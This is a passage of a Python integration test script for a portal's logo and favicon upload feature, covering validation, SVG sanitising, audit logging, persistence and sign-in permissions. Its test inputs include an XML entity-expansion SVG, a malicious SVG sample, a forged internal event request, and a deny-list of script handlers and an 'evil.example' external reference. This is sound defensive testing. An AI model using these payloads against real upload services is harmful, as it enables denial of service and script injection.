    check("EXE refused", r["status"] == 400 and "program" in r["body"], r["body"])
    r = upload(200, cookie, csrf, "logo", b"\x89PNG\r\n\x1a\n" + b"\0" * (2 * 1024 * 1024 + 1))
    check("oversized upload refused (2 MB) with a message", r["status"] == 400 and "maximum" in r["body"], r["body"][:200])
    r = upload(200, cookie, csrf, "logo", b"\0" * (9 * 1024 * 1024))
    check("very large request stopped by Caddy (8 MB cap)", r["status"] == 413 or r["status"] == 0, r["status"])
    r = upload(200, cookie, csrf, "favicon", mkpng(300, 100, (0, 0, 0, 255)))
    check("non-square favicon refused", r["status"] == 400 and "square" in r["body"], r["body"])
    r = upload(200, cookie, csrf, "logo", mkpng(16, 16, (0, 0, 0, 255)))
    check("tiny logo refused", r["status"] == 400 and "32 pixels" in r["body"], r["body"])
    bomb = b'<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY a "aaaaaaaa"><!ENTITY b "&a;&a;&a;&a;">]><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><text>&b;</text></svg>'
    r = upload(200, cookie, csrf, "logo", bomb)
    check("SVG with DOCTYPE/entities refused", r["status"] == 400 and "DOCTYPE" in r["body"], r["body"])
    r = upload(200, cookie, csrf, "logo", EVIL_SVG)
    check("malicious SVG accepted only after sanitizing (warning lists removals)",
          r["status"] == 200 and any("Removed" in w for w in (r["json"] or {}).get("warnings", [])), r["body"][:300])
    check("live portal unchanged before Save", live_v() == v0)
    pv = req_raw(200, "GET", "/_admin/brand/preview/logo/logo.svg", headers={"Cookie": cookie})
    low = pv["body"].lower()
    check("staged SVG has no script/handlers/foreignObject/external refs",
          pv["status"] == 200 and "<rect" in low and not any(x in low for x in ("script", "onload", "onclick", "foreignobject", "evil.example", "<image")),
          pv["body"][:300])
    r = brand_post(200, cookie, csrf, "save?kind=logo")
    check("Save publishes the logo", r["status"] == 200, r["body"])
    v1 = live_v()
    page = req(201, "GET", "/")["body"]
    check("cache-busting: new version in the page right away", v1 != v0 and f"/brand/logo.svg?v={v1}" in page and f"?v={v0}" not in page, (v0, v1))
    r = req_raw(201, "GET", f"/brand/logo.svg?v={v1}")
    check("public SVG served sanitized with a sandbox CSP", r["status"] == 200 and "script" not in r["body"].lower()
          and "sandbox" in r["headers"].get("content-security-policy", ""), r["headers"].get("content-security-policy"))
    ev = in_audit("import glob\nfor f in sorted(glob.glob('/data/events-*.jsonl')):\n    for l in open(f):\n        if '\"branding\"' in l: print(l.strip())")
    recs = [json.loads(x) for x in ev.splitlines() if x.strip()]
    last = (recs[-1] if recs else {}).get("event", {})
    check("change is in the hash-chained audit log (who/what/version)",
          last.get("kind") == "branding" and last.get("data", {}).get("by") == "admin"
          and last.get("data", {}).get("action") == "set-logo" and last.get("data", {}).get("version") == v1
          and bool((recs[-1] or {}).get("chain")), last)
    check("audit record holds no file contents", "<svg" not in ev and "rect" not in ev and "base64" not in ev)
    r = req_raw(205, "POST", "/internal/event", body=json.dumps({"kind": "branding", "action": "forged"}))
    forged = in_audit("import glob\nprint(sum(open(f).read().count('forged') for f in glob.glob('/data/events-*.jsonl')))").strip()
    check("/internal/event not reachable from outside", r["status"] in (403, 404, 405) and forged == "0", (r["status"], forged))
    r = sh(["docker", "exec", f"{P}-probe-201", "python3", "-c",
            "import urllib.request,json;r=urllib.request.Request('http://172.31.250.10:8081/internal/event',data=b'{}',method='POST');"
            "\ntry:\n urllib.request.urlopen(r,timeout=5);print('open')\nexcept Exception as e: print('closed',e)"], check=False)
    check("/internal/event not exposed on the break-glass listener", "open" not in r.stdout.split()[:1], r.stdout)

    section("branding CLI, reset, persistence")
    r = brand_cli("set-favicon", "--by", "integration", data=mkpng(256, 256, (221, 51, 51, 255)))
    check("CLI set-favicon", r.returncode == 0 and b"live" in r.stdout, r.stdout + r.stderr)
    v2 = live_v()
    r = brand_cli("set-logo", "--by", "integration", data=b"just some text")
    check("CLI refuses a wrong file type", r.returncode == 1 and b"Only PNG, SVG or ICO" in r.stderr, r.stderr)
    check("refused upload changes nothing", live_v() == v2)
    sh(["docker", "restart", "panda-brand"])
    for _ in range(30):
        if req_raw(200, "GET", "/_admin/brand/")["status"] == 200:
            break
        time.sleep(2)
    check("restart keeps the uploaded set", live_v() == v2)
    dc("up", "-d", "--force-recreate", "--no-deps", "brand", "caddy")
    for _ in range(30):
        if req(201, "GET", "/")["status"] == 200:
            break
        time.sleep(2)
    check("recreated containers keep the uploaded set", live_v() == v2 and f"?v={v2}" in req(201, "GET", "/")["body"])
    show = json.loads(brand_cli("show").stdout or b"{}")
    check("show: logo uploaded by admin, favicon by integration",
          (show.get("logo") or {}).get("by") == "admin" and (show.get("favicon") or {}).get("by") == "integration", show)
    check("old sessions end on restart (sign in again)", upload(200, cookie, csrf, "logo", mkpng(64, 64, (0, 0, 0, 255)))["status"] == 403)
    cookie, csrf, _ = brand_login(200, "admin", ADMIN_PW)
    r = brand_post(200, cookie, csrf, "reset?kind=all")
    check("Reset to default restores the original set (same version as before)", r["status"] == 200 and live_v() == v0, (live_v(), v0))
    hist = brand_cli("history").stdout.decode()
    check("history lists set/reset with who", "reset-all" in hist and "set-favicon" in hist and "admin" in hist, hist[-400:])

    section("branding: who may sign in")
    admin("group", "add", "branding-it-others")
    pw = "Br-" + secrets.token_urlsafe(12)
    sh(["docker", "exec", "-i", "-e", "PANDA_OPERATOR=integration", "panda-audit", "python3", "/app/panda_admin.py",
        "tech", "add", "brand-tech", "--group", "branding-it-others"], pw)
    c, _, r = brand_login(200, "brand-tech", pw)
    check("user outside admins/technicians group refused", c is None and "may not change branding" in r["body"], r["body"][-300:])
    admin("group", "add", "technicians")
    pw2 = "Br-" + secrets.token_urlsafe(12)
    sh(["docker", "exec", "-i", "-e", "PANDA_OPERATOR=integration", "panda-audit", "python3", "/app/panda_admin.py",
        "tech", "add", "brand-tech2", "--group", "technicians"], pw2)
    c, cs, _ = brand_login(200, "brand-tech2", pw2)
    check("technicians group member signs in", bool(c and cs))
    admin("tech", "revoke", "brand-tech2")
    check("revoked technician's session stops at once", upload(200, c, cs, "logo", mkpng(64, 64, (0, 0, 0, 255)))["status"] == 403)


def main():
    tests = [t_smoke_connect, t_portal, t_admin_allowlist, t_breakglass, t_validator, t_login_guard, t_enrollment,
             t_revocation, t_technicians, t_branding, t_audit_chain, t_backup_restore, t_portal_release]
    only = os.environ.get("ONLY")
    for t in tests:
        if only and not any(o in t.__name__ for o in only.split(",")):
            continue
        try:
            t()
        except Exception as e:  # a crashed section is a failure, keep going
            check(f"{t.__name__} ran to completion", False, f"{type(e).__name__}: {e}")
    failed = [n for n, ok in RESULTS if not ok]
    print(f"\n{len(RESULTS) - len(failed)}/{len(RESULTS)} checks passed")
    if failed:
        print("FAILED:\n  " + "\n  ".join(failed))
        sys.exit(1)


if __name__ == "__main__":
    main()
